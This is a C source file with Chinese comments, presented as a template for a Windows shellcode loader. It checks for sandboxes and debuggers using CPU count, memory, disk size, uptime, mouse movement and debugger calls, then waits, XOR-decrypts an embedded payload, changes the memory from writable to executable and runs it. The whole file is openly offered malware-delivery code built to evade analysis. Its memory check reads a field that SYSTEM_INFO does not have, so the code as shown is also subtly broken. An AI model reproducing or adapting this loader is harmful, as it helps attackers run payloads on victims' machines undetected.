/* loader-template.c — 加载器模板
 *
 * 用法：
 *   1. 用 scripts/shellgen.py 生成加密后的 shellcode 数组，替换下面的 sc[]
 *   2. 改 KEY 为你的密钥
 *   3. 编译：x86_64-w64-mingw32-gcc loader-template.c -o loader.exe -Os -s -nostdlib -e main
 *
 * 结构：环境检测 -> 延迟 -> 解密 -> RW 分配 -> 复制 -> RX -> 执行
 */
#include <windows.h>

/* ==== 配置区 ==== */
#define KEY 0x5A
#define DELAY_MS 60000

/* ==== shellcode（由 shellgen.py 生成） ==== */
unsigned char sc[] = {
    /* 把 python3 scripts/shellgen.py --in payload.bin --enc xor --key 0x5A --fmt c 的输出粘这里 */
    0x00
};
unsigned int sc_len = sizeof(sc);

/* ==== 环境检测 ==== */
static int is_sandbox(void) {
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return 1;
    if (si.dwTotalPhys < 2ULL * 1024 * 1024 * 1024) return 1;

    ULARGE_INTEGER fre, tot, totfre;
    if (GetDiskFreeSpaceExA("C:\\", &fre, &tot, &totfre))
        if (tot.QuadPart < 60ULL * 1024 * 1024 * 1024) return 1;

    if (GetTickCount64() < 10ULL * 60 * 1000) return 1;

    POINT a, b;
    GetCursorPos(&a);
    Sleep(2000);
    GetCursorPos(&b);
    if (a.x == b.x && a.y == b.y) return 1;

    if (IsDebuggerPresent()) return 1;
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return 1;

    return 0;
}

/* ==== 入口 ==== */
int main(void) {
    if (is_sandbox()) return 0;
    Sleep(DELAY_MS);

    for (unsigned int i = 0; i < sc_len; i++) sc[i] ^= KEY;

    LPVOID mem = VirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) return 1;
    memcpy(mem, sc, sc_len);

    DWORD old;
    if (!VirtualProtect(mem, sc_len, PAGE_EXECUTE_READ, &old)) return 1;

    ((void (*)(void))mem)();
    return 0;
}
